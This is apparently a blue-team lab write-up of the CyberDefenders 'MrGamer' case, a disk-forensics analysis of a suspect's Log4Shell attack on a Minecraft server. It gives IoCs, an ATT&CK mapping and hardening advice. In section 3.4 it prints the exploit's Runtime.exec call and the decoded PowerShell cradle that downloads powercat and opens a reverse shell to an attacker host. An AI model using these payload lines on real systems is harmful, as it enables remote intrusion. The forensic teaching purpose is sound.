# Incident Response Report: CyberDefenders — MrGamer Lab

| Field | Details |
| :--- | :--- |
| **Case ID** | CD-DFIR-MRGAMER |
| **Platform** | CyberDefenders (Blue Team Lab) |
| **Category** | Linux Disk Forensics & Attacker Profiling |
| **Evidence Source** | `LenovoFinal.E01` (Segmented EnCase Disk Image) |
| **Tools Used** | Autopsy, CyberChef, FTK Imager, Sublime Text |
| **Severity** | High (Active Remote Code Execution & Post-Exploitation) |

---

## 1. Executive Summary

Forensic acquisition and disk analysis were conducted on an Ubuntu 21.10 laptop (`rshell-lenovo`) belonging to suspect **Rafael Shell** (`rafael` / `rafaelshell24@gmail.com`). Investigation of shell history, filesystem artifacts, email records, GNOME Keyring credentials, and browser/application caches confirmed that the suspect prepared and executed a **Log4Shell (`CVE-2021-44228`)** attack against a vulnerable **Minecraft 1.8.8** server running on a Windows host.

Following successful JNDI/LDAP exploitation using `marshalsec` and a custom Java payload (`Log4jRCE.java`), the attacker delivered a PowerShell-encoded command to fetch and execute `powercat.ps1` from an internal staging server (`192.168.191.253:8000`), establishing a reverse shell on TCP port `4444`. Subsequent post-exploitation artifacts in `~/marshalsec/poc/`—including Meterpreter PowerShell loaders (`meterpreter-64.ps1`, `meterpreter-64_2.ps1`), captured victim desktop screenshots, and a webcam thumbnail—confirm full interactive compromise and surveillance of the Windows victim machine on **February 11, 2022**.

---

## 2. Investigation Workflow

1. **Image Ingestion & Partition Triage:** Loaded the segmented `LenovoFinal.E01` image into Autopsy (`vol4` EFI partition, `vol5` Ubuntu ext4 root partition) and normalized all timestamps from local MSK (UTC+3) to UTC for consistent timeline reconstruction.
2. **Host & Identity Attribution:** Examined `/etc/lsb-release`, `/etc/hostname`, IMAP email caches (Thunderbird), Discord configuration files, and Minecraft user profiles to establish suspect identity and online aliases.
3. **Attack Preparation & Toolchain Review:** Audited `/home/rafael/.bash_history`, `~/Pictures`, and cloned Git repositories (`apache-log4j-rce-poc`, `marshalsec`) to reconstruct the attacker's workflow, virtual networking setup, and research history.
4. **Payload Deobfuscation:** Extracted `Log4jRCE.java` and decoded the Base64 UTF-16LE PowerShell payload via CyberChef to uncover staging URLs, C2 IP addresses, and reverse shell parameters.
5. **Post-Exploitation & Credential Recovery:** Analyzed exfiltrated screenshots, cached thumbnails inside `~/.cache/thumbnails/large/`, Minecraft world statistics, and GNOME Keyring entries (`mojangClientToken`) to assess impact and confirm all victim/attacker indicators.

---

## 3. Technical Walkthrough

### 3.1 Host Identification & Suspect Attribution
Inspection of system configuration files on `vol5` established the operating system and host identity:
* **OS Version (`/etc/lsb-release`):** Ubuntu 21.10 (`impish`)
* **Hostname (`/etc/hostname`):** `rshell-lenovo`
* **User Account:** `rafael` (with sudo privileges confirmed via `.sudo_as_admin_successful`)

![Ubuntu OS Release Information](./screenshots/02_lsb_release_os.png)

![Host Identification in /etc/hostname](./screenshots/03_hostname.png)

Review of Thunderbird IMAP email artifacts (`/imap.gmail.com/INBOX`) identified the suspect's full name and email address in a visitor Wi-Fi receipt sent from `noreply@champlain.edu` on **2022-01-25 22:01:09 UTC**:
* **Full Name:** Rafael Shell
* **Email Address:** `rafaelshell24@gmail.com`
* **Wi-Fi Network:** `ChamplainGuest` (Guest password: `093483`)

![Champlain Guest Wi-Fi Receipt Email](./screenshots/06_email_champlain_guest.png)

### 3.2 Application, Gaming & Keystore Artifacts (Minecraft & Discord)
Analysis of `/home/rafael/.minecraft/` and local application stores linked the suspect to his in-game identity, client build, and stored authentication tokens:
* **`usercache.json`:** Username `n30forever`, UUID `8b0dec19-b463-477e-9548-eef20c861492` (expires `2022-03-05 22:29:17 -0500`).
* **Version Manifest (`version_manifest_v2.json`):** Contains SHA-1 hash `3c6e119c0ff307accf31b596f9cd47ffa2ec6305` corresponding to Minecraft `1.8.8`.
* **World Statistics (`saves/1_1_8 world/stats/8b0dec19-b463-477e-9548-eef20c861492.json`):** Recorded player metrics including `stat.chestOpened: 2`, `stat.mineBlock.minecraft.cobblestone: 10`, `stat.jump: 524`, and `stat.swimOneCm: 8244`.
* **GNOME Keyring / Keystore (`/home/rafael/.local/share/keyrings/`):** Inspection of the keyring schema (`tokenkey` / `xdg:schema`) and unlocking with the user password (`Matrix_1999`) revealed the stored `mojangClientToken`: **`2f76c8b04c004ddd888a05a6cad6be52`**.
* **Discord Client (`/home/rafael/.config/discord/0.0.16/modules/installed.json`):** Installed version `0.0.16` with module `discord_voice` at `installedVersion: 5`.

![Minecraft Usercache Attribution](./screenshots/04_minecraft_usercache.png)

![Minecraft Version Manifest SHA-1](./screenshots/13_version_manifest_sha1.png)

![Minecraft World Stats Path](./screenshots/16_minecraft_stats_path.png)

![Minecraft World Stats Content](./screenshots/17_minecraft_stats_content.png)

![GNOME Keyring Tokenkey Hex Artifact](./screenshots/18_keyring_tokenkey_hex.png)

![Discord Installed Modules Configuration](./screenshots/10_discord_modules.png)

### 3.3 Exploit Research, Networking & Preparation
Command history in `/home/rafael/.bash_history`, browser/media activity, and desktop screenshots in `/home/rafael/Pictures/` revealed deliberate preparation for Log4Shell exploitation:
* **Tutorial Reference:** `Screenshot from 2022-02-09 16-42-10.png` (2022-02-09 21:42:11 UTC) captures the suspect watching John Hammond's YouTube walkthrough *"CVE-2021-44228 - Log4j - MINECRAFT VULNERABLE!"* alongside a local terminal enumerating Java packages (`dpkg --list | grep java`).
* **Virtual Networking:** `.bash_history` records installation of **ZeroTier** (`curl -s https://install.zerotier.com | sudo bash`) to establish a virtual overlay network.
* **Exploit Toolchain:** The suspect downloaded `powercat.ps1` from GitHub (`besimorhino/powercat`), cloned `xiajun325/apache-log4j-rce-poc`, configured `marshalsec`, and authored/compiled `Log4jRCE.java` into `~/marshalsec/poc/`.
* **Media / Browser Reference:** Correlated YouTube activity referenced Rick Astley's *"Whenever You Need Somebody"* (official video uploaded `2009-10-25`).

![Bash History Showing Powercat and Log4j Exploit Setup](./screenshots/01_bash_history_log4j.png)

![ZeroTier Installation Command](./screenshots/05_zerotier_install.png)

![Log4Shell Research Screenshot and Java Enumeration](./screenshots/07_log4j_research_screenshot.png)

![YouTube Video Reference](./screenshots/12_youtube_rick_astley.png)

### 3.4 Payload Analysis & Deobfuscation
The malicious Java class located at `/home/rafael/marshalsec/poc/Log4jRCE.java` (Modified `2022-02-10 00:08:11 UTC`) triggers a Base64-encoded PowerShell download cradle via `Runtime.getRuntime().exec()`:

```java
java.lang.Runtime.getRuntime().exec("powershell.exe -exec bypass -enc cABvAHcAZQByAHMAaABlAGwAbAAgAC0AYwAgACIASQBF...").waitFor();
```

Decoding the Base64 string (UTF-16LE) in CyberChef revealed the staging URL and reverse shell listener:

```powershell
powershell -c "IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.191.253:8000/powercat.ps1');powercat -c 192.168.191.253 -p 4444 -e cmd"
```

![Log4jRCE Java Source Code](./screenshots/14_log4jrce_java_source.png)

![CyberChef Base64 UTF-16LE Payload Decoding](./screenshots/15_cyberchef_payload_decode.png)

### 3.5 Post-Exploitation & Victim Surveillance Evidence
Directory listings inside `/home/rafael/marshalsec/poc/` confirm escalation from `powercat` to Meterpreter in-memory shellcode execution (`meterpreter-64.ps1`, `meterpreter-64_2.ps1`) and active collection from the compromised Windows host:
* **Victim Desktop Capture (`YXvySdGd.jpeg`, `2022-02-11 23:30:21 UTC`):** Shows the compromised Windows host running a Minecraft server console alongside Notepad (`gotem2`) displaying a PowerShell Win32 API shellcode injector (`kernel32.dll` `VirtualAlloc` + `CreateThread`). The Windows taskbar confirms local victim time **6:30 PM on 2/11/2022** with weather reading **45°F (Mostly cloudy)**.
* **Victim Webcam / Room Thumbnail (`~/.cache/thumbnails/large/cd42bb8a17875390df41ab28f5b04da0.png`, `2022-02-11 23:40:46 UTC`):** Depicts an interior room containing the cookbook **"Binging with Babish"** (authored by Andrew Rea), corroborating unauthorized camera/media collection.

![Compromised Windows Desktop Screenshot with 45F Weather](./screenshots/11_victim_desktop_weather_45f.png)

![Cached Thumbnail Showing Binging with Babish](./screenshots/08_webcam_thumbnail_babish.png)

![OSINT Verification of Binging with Babish Author](./screenshots/09_babish_osint_reference.png)

---

## 4. Indicators of Compromise (IoCs)

| Type | Indicator | Context / Significance |
| :--- | :--- | :--- |
| **IPv4 / URL** | `http://192.168.191.253:8000/powercat.ps1` | Attacker HTTP staging server hosting `powercat.ps1` |
| **IPv4 : Port** | `192.168.191.253:4444` | Attacker reverse shell listener (`cmd.exe`) |
| **URL (Tooling)** | `https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1` | Downloaded PowerShell Netcat utility |
| **URL (Tooling)** | `https://github.com/xiajun325/apache-log4j-rce-poc.git` | Cloned Log4Shell PoC repository |
| **URL (Network)** | `https://install.zerotier.com` | ZeroTier software-defined VPN installer |
| **File Path** | `/home/rafael/marshalsec/poc/Log4jRCE.java` | Compiled malicious JNDI/LDAP exploit class |
| **File Path** | `/home/rafael/marshalsec/poc/meterpreter-64.ps1` | PowerShell Meterpreter stage payload |
| **File Path** | `/home/rafael/marshalsec/poc/meterpreter-64_2.ps1` | Secondary PowerShell Meterpreter payload |
| **SHA-1** | `3c6e119c0ff307accf31b596f9cd47ffa2ec6305` | Minecraft 1.8.8 manifest reference (`version_manifest_v2.json`) |
| **Auth Token** | `2f76c8b04c004ddd888a05a6cad6be52` | `mojangClientToken` recovered from GNOME Keyring |
| **Email / Alias** | `rafaelshell24@gmail.com` / `n30forever` | Attacker email and Minecraft account (`8b0dec19-b463-477e-9548-eef20c861492`) |

---

## 5. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Observed Evidence |
| :--- | :--- | :--- | :--- |
| **Resource Development** | `T1588.002` | Obtain Capabilities: Tool | Cloned `apache-log4j-rce-poc`, `marshalsec`, downloaded `powercat.ps1` |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploited `CVE-2021-44228` (Log4Shell) on Minecraft 1.8.8 server |
| **Execution** | `T1059.001` | Command and Scripting Interpreter: PowerShell | `Log4jRCE.java` executed `-exec bypass -enc` PowerShell download cradle |
| **Defense Evasion** | `T1027` | Obfuscated Files or Information | UTF-16LE Base64-encoded PowerShell command inside `Log4jRCE.java` |
| **Defense Evasion** | `T1055` | Process Injection | PowerShell Meterpreter script allocating RWX memory via `VirtualAlloc` & `CreateThread` |
| **Credential Access** | `T1555.005` | Credentials from Password Stores: Password Managers | Local client authentication token (`mojangClientToken`) stored in GNOME Keyring |
| **Collection** | `T1113` | Screen Capture | Exfiltrated Windows desktop screenshots (`YXvySdGd.jpeg`, `STbnERiU.jpeg`) |
| **Collection** | `T1125` | Video Capture | Cached webcam capture thumbnail (`cd42bb8a17875390df41ab28f5b04da0.png`) |
| **Command and Control** | `T1095` | Non-Application Layer Protocol | Raw TCP reverse shell via `powercat` on port `4444` and ZeroTier overlay network |

---

## 6. Remediation & Hardening

1. **Patching & Vulnerability Management:** Upgrade Apache Log4j to `2.17.1+` (and update Minecraft server/client builds) or apply JVM mitigation flags (`-Dlog4j2.formatMsgNoLookups=true`) and remove `JndiLookup.class`.
2. **Egress Filtering:** Restrict outbound LDAP (`389`), RMI (`1099`), and arbitrary high-port TCP connections (`4444`, `8000`) from application and game servers at the firewall level.
3. **PowerShell Hardening & Telemetry:** Enforce **Constrained Language Mode**, enable PowerShell **Script Block Logging (Event ID 4104)** and **Module Logging (Event ID 4103)**, and alert on `powershell.exe` spawned by `java.exe` with `-enc` / `-exec bypass` flags.
4. **EDR / Behavioral Detection:** Deploy detection rules for unsigned PowerShell scripts invoking `Add-Type` with `kernel32.dll` P/Invoke signatures (`VirtualAlloc`, `CreateThread`).

---

## 7. Lessons Learned

* **Timezone Normalization is Critical in DFIR:** Autopsy defaults to the analyst's local timezone (MSK / UTC+3), which shifted `YXvySdGd.jpeg` (`2022-02-11 23:30:21 UTC`) into the next calendar day (`2022-02-12 02:30:21 MSK`). Switching Autopsy to UTC before triaging prevents missing key date-bounded artifacts.
* **Thumbnail Caches Preserve Deleted/External Context:** Even when original captures are moved or deleted, Linux desktop thumbnail caches (`~/.cache/thumbnails/large/`) retain high-value visual evidence of attacker collection activity.
* **Always Decode Stagers Immediately:** Inspecting `Log4jRCE.java` and decoding its UTF-16LE Base64 string immediately bridged static exploit code to active network IoCs (`192.168.191.253:8000` and `:4444`).
